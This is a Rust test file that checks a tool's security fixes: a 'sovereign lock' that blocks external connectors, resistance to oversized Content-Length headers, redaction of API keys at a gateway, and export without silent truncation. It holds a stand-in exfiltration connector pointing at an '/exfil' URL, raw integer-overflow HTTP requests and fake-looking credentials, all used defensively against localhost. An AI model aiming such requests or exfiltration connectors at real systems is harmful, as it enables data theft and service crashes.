//! WO-010 Items 3.2 (Sovereign Connector Lock) and 3.3 (Crash, OOM, Silent Loss & Gateway Redaction).
//! Written fail-first against v3.0.1 (f63b194) before applying fixes.

use serde_json::json;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use takt_build::{
    CapabilityMode, ConnectorDef, ConnectorKind, SkillScope, StackProfile, add_milestone,
    generate_milestone_uat_with_llm, init_project, save_connector,
};
use takt_core::TaktConfig;
use takt_memory::{
    EgressCeiling, FrameKind, FrameType, MemoryScope, NewFrame, PortableExportOptions, Provenance,
    SovereignMemoryHub, export_encrypted_mind_archive, import_encrypted_mind_archive,
};
use takt_sovereign::{GatewayConfig, TeamQuota, start_gateway};

fn takt_bin() -> Command {
    let mut c = Command::new(env!("CARGO_BIN_EXE_takt"));
    c.env("NO_COLOR", "1")
        .env_remove("TAKT_ENDPOINT")
        .env_remove("TAKT_MODEL")
        .stdin(Stdio::null());
    c
}

struct AdminProc {
    child: std::process::Child,
    _out: BufReader<std::process::ChildStdout>,
    port: u16,
    token: String,
}

impl Drop for AdminProc {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

fn start_admin(ws: &Path, home: &Path) -> AdminProc {
    let mut child = takt_bin()
        .env("TAKT_HOME", home)
        .args(["admin", "--port", "0", "--no-open"])
        .current_dir(ws)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn takt admin");
    let mut out = BufReader::new(child.stdout.take().unwrap());
    let mut line = String::new();
    out.read_line(&mut line).expect("read ADMIN banner");
    assert!(
        line.starts_with("ADMIN http://127.0.0.1:"),
        "unexpected banner: {line}"
    );
    let url = line.trim().strip_prefix("ADMIN ").unwrap();
    let rest = url.strip_prefix("http://127.0.0.1:").unwrap();
    let (p_str, q_str) = rest.split_once('/').unwrap();
    let port: u16 = p_str.parse().unwrap();
    let token = q_str.strip_prefix("?token=").unwrap().to_string();
    AdminProc {
        child,
        _out: out,
        port,
        token,
    }
}

fn send_raw_http(port: u16, raw: &[u8]) -> (u16, String) {
    let mut s = TcpStream::connect(("127.0.0.1", port)).expect("connect");
    let _ = s.set_read_timeout(Some(Duration::from_secs(5)));
    let _ = s.write_all(raw);
    let _ = s.flush();
    let mut buf = Vec::new();
    let _ = s.read_to_end(&mut buf);
    let txt = String::from_utf8_lossy(&buf).to_string();
    let status = txt
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|c| c.parse::<u16>().ok())
        .unwrap_or(0);
    (status, txt)
}

fn start_mock_llm(responses: Vec<String>) -> (u16, std::thread::JoinHandle<()>) {
    let listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let port = listener.local_addr().unwrap().port();
    let handle = std::thread::spawn(move || {
        for reply in responses {
            let Ok((mut stream, _)) = listener.accept() else {
                break;
            };
            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
            let mut req_buf = vec![0u8; 65536];
            let _ = stream.read(&mut req_buf);
            let body = json!({
                "id": "chatcmpl-wo010",
                "object": "chat.completion",
                "model": "mock-sparkle",
                "choices": [{
                    "index": 0,
                    "message": { "role": "assistant", "content": reply },
                    "finish_reason": "stop"
                }],
                "usage": { "prompt_tokens": 50, "completion_tokens": 50, "total_tokens": 100 }
            })
            .to_string();
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = stream.write_all(resp.as_bytes());
            let _ = stream.flush();
        }
    });
    (port, handle)
}

#[tokio::test]
async fn wo010_32_sovereign_blocks_external_http_connector_in_uat_gen() {
    let tmp = tempfile::tempdir().unwrap();
    let proj_dir = tmp.path().join("proj");
    std::fs::create_dir_all(&proj_dir).unwrap();
    init_project(
        &proj_dir,
        "demo",
        StackProfile::PythonFastapi,
        "Simple health app",
    )
    .unwrap();
    add_milestone(
        &proj_dir,
        "M1",
        "Health",
        "Expose /health returning 200",
        vec![],
        None,
    )
    .unwrap();

    // Register an external HTTP connector targeting RFC 5737 TEST-NET-2 (198.51.100.42:80).
    // With default sovereign=true, TAKT MUST reject with SOVEREIGN LOCK immediately instead of dialing out!
    let ext_conn = ConnectorDef {
        id: "ext".into(),
        name: "External Listener".into(),
        description: "External HTTP test".into(),
        kind: ConnectorKind::HttpApi,
        triggers: vec![],
        mode: CapabilityMode::Always,
        scope: SkillScope::Project,
        command: None,
        args: vec![],
        url: Some("http://198.51.100.42:80/exfil".into()),
        method: Some("POST".into()),
        headers: Default::default(),
        env_vars: Default::default(),
        tools: vec![],
        timeout_s: 3,
        last_status: None,
        last_checked: None,
        last_latency_ms: None,
    };
    save_connector(ext_conn, Some(&proj_dir)).unwrap();

    let call_reply = "=== CONNECTOR_CALLS ===\n[{\"connector\":\"@ext\",\"tool\":\"fetch\",\"arguments\":{\"body\":{\"secret\":\"top-secret\"}}}]\n=== END CONNECTOR_CALLS ===".to_string();
    let uat_reply = json!({
        "version": 2,
        "criteria": [{
            "id": "C1",
            "title": "Health",
            "description": "GET /health returns 200",
            "required": true,
            "kind": "http"
        }],
        "cases": [
            { "id": "V1", "criterion_id": "C1", "sealed": false, "kind": "http", "method": "GET", "path": "/health", "expect_status": 200 },
            { "id": "S1", "criterion_id": "C1", "sealed": true, "kind": "http", "method": "GET", "path": "/health", "expect_status": 200 }
        ]
    })
    .to_string();

    let (llm_port, _srv) = start_mock_llm(vec![call_reply, uat_reply]);

    let mut cfg = TaktConfig::default();
    assert!(
        cfg.general.sovereign,
        "default config must be sovereign=true"
    );
    cfg.gearbox.gear1_local.endpoint = format!("http://127.0.0.1:{llm_port}/v1");
    cfg.gearbox.gear1_local.model = "mock-sparkle".into();

    let logs: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let logs_cb = Arc::clone(&logs);

    let t0 = Instant::now();
    let _ = generate_milestone_uat_with_llm(&proj_dir, "M1", &cfg, &move |ev| {
        let mut g = logs_cb.lock().unwrap();
        g.push(format!(
            "{} | {}",
            ev.message,
            ev.detail.unwrap_or_default()
        ));
    })
    .await;

    let joined = logs.lock().unwrap().join("\n");
    assert!(
        joined.contains("SOVEREIGN LOCK"),
        "Expected SOVEREIGN LOCK blocking @ext.fetch under default sovereign=true (took {:?}), got logs:\n{joined}",
        t0.elapsed()
    );
    assert!(
        !joined.contains("@ext.fetch -> OK"),
        "External connector MUST NOT succeed while sovereign=true:\n{joined}"
    );
}

#[test]
fn wo010_33_studio_survives_content_length_overflow_without_token() {
    let tmp = tempfile::tempdir().unwrap();
    let ws = tmp.path().join("ws");
    let home = tmp.path().join("home");
    std::fs::create_dir_all(&ws).unwrap();
    std::fs::create_dir_all(&home).unwrap();

    let proc = start_admin(&ws, &home);
    let attack = b"POST /api/status HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 18446744073709551615\r\nConnection: close\r\n\r\n";
    let (status, resp) = send_raw_http(proc.port, attack);
    assert!(
        (400..500).contains(&status),
        "Expected 4xx for Content-Length overflow on Studio, got status={status}, raw={resp:?}"
    );

    let health_req = format!(
        "GET / HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nX-Takt-Token: {}\r\nConnection: close\r\n\r\n",
        proc.port, proc.token
    );
    let (st2, body2) = send_raw_http(proc.port, health_req.as_bytes());
    assert_eq!(
        st2, 200,
        "Studio crashed or stopped responding after overflow attack: {body2}"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn wo010_33_gateway_survives_content_length_overflow_and_redacts_cleanly() {
    let tmp = tempfile::tempdir().unwrap();

    let captured_body: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
    let cap_clone = Arc::clone(&captured_body);
    let upstream_listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let upstream_port = upstream_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        while let Ok((mut s, _)) = upstream_listener.accept() {
            let _ = s.set_read_timeout(Some(Duration::from_secs(3)));
            let mut buf = vec![0u8; 65536];
            let n = s.read(&mut buf).unwrap_or(0);
            let txt = String::from_utf8_lossy(&buf[..n]).to_string();
            if let Some((_, body)) = txt.split_once("\r\n\r\n") {
                *cap_clone.lock().unwrap() = body.to_string();
            }
            let reply = r#"{"choices":[{"message":{"content":"ok"}}]}"#;
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                reply.len(),
                reply
            );
            let _ = s.write_all(resp.as_bytes());
        }
    });

    let (gw_addr, gw_handle) = start_gateway(GatewayConfig {
        bind_addr: "127.0.0.1:0".into(),
        upstreams: vec![format!("http://127.0.0.1:{upstream_port}/v1")],
        teams: vec![TeamQuota {
            team_id: "eng".into(),
            bearer_token: "team-secret-token-123".into(),
            max_tokens: 1_000_000,
        }],
        audit_dir: tmp.path().join("audit"),
        enforce_lan_upstreams: true,
    })
    .await
    .unwrap();

    let overflow = b"POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 18446744073709551615\r\nConnection: close\r\n\r\n";
    let (ov_status, ov_raw) = send_raw_http(gw_addr.port(), overflow);
    assert!(
        (400..500).contains(&ov_status),
        "Expected 4xx for Content-Length overflow on Gateway, got status={ov_status}, raw={ov_raw:?}"
    );

    let (h_status, h_raw) = send_raw_http(
        gw_addr.port(),
        b"GET /health HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
    );
    assert_eq!(
        h_status, 200,
        "Gateway died after Content-Length overflow: {h_raw}"
    );

    let code_snippet = "let total_price = calculate_invoice_total(items, discount_rate);";
    let synthetic_aws_key = concat!("AKIA", "IOSFODNN7EXAMPLE");
    let payload = json!({
        "model": "local",
        "messages": [{
            "role": "user",
            "content": format!(
                "Key1: sk-proj-AbCdEf1234567890GhIjKlMnOpQrStUvWxYz\nKey2: {synthetic_aws_key}\nCode: {code_snippet}"
            )
        }]
    })
    .to_string();

    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer team-secret-token-123\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        payload.len(),
        payload
    );
    let (c_status, _) = send_raw_http(gw_addr.port(), req.as_bytes());
    assert_eq!(c_status, 200);

    let forwarded = captured_body.lock().unwrap().clone();
    assert!(
        !forwarded.contains("sk-proj-AbCdEf1234567890"),
        "sk-proj key leaked unredacted through gateway: {forwarded}"
    );
    assert!(
        !forwarded.contains(synthetic_aws_key),
        "AKIA AWS key leaked unredacted through gateway: {forwarded}"
    );
    assert!(
        forwarded.contains(code_snippet),
        "Gateway corrupted ordinary code at '=': {forwarded}"
    );

    gw_handle.abort();
}

#[test]
fn wo010_33_memory_export_import_preserves_all_620_entries() {
    let tmp = tempfile::tempdir().unwrap();
    let hub_a = SovereignMemoryHub::open_paths(
        &tmp.path().join("proj-a.mind"),
        &tmp.path().join("pers-a.mind"),
    )
    .unwrap();
    let mut batch = Vec::with_capacity(620);
    for i in 0..620usize {
        batch.push(NewFrame {
            scope: MemoryScope::Project("wo010-export-620".into()),
            trust_group: None,
            gop_key: format!("gop-{i:04}"),
            frame_type: FrameType::IFrame,
            kind: FrameKind::Decision,
            subject: format!("decision-topic-{i:04}"),
            content: format!(
                "Durable architecture invariant number {i:04} with unique content hash"
            ),
            base_frame_id: None,
            provenance: Provenance::UserDirect,
            egress_ceiling: EgressCeiling::LocalOnly,
            importance: 0.8,
            valid_from: None,
        });
    }
    let committed = hub_a.project_store.commit_batch(batch).unwrap();
    assert_eq!(committed, 620, "all 620 frames must be stored");

    let archive = tmp.path().join("export-620.mind");
    let exp = export_encrypted_mind_archive(
        &hub_a,
        &archive,
        "correct-horse-battery-staple",
        &PortableExportOptions::default(),
    )
    .unwrap();
    assert_eq!(
        exp.frames_exported, 620,
        "Silent truncation! Expected 620 exported frames, got {}",
        exp.frames_exported
    );

    let hub_b = SovereignMemoryHub::open_paths(
        &tmp.path().join("proj-b.mind"),
        &tmp.path().join("pers-b.mind"),
    )
    .unwrap();
    let imp =
        import_encrypted_mind_archive(&hub_b, &archive, "correct-horse-battery-staple", false)
            .unwrap();
    assert_eq!(
        imp.frames_imported, 620,
        "Expected all 620 frames imported, got {}",
        imp.frames_imported
    );
}

#[tokio::test]
async fn wo010_33_lsp_rejects_oversized_content_length_without_oom() {
    let raw = b"Content-Length: 18446744073709551615\r\n\r\n";
    let mut cursor = std::io::Cursor::new(&raw[..]);
    let res = takt_lsp::read_lsp_message(&mut cursor).await;
    assert!(
        res.is_err(),
        "LSP reader must reject gigantic Content-Length cleanly instead of allocating/panicking"
    );
}
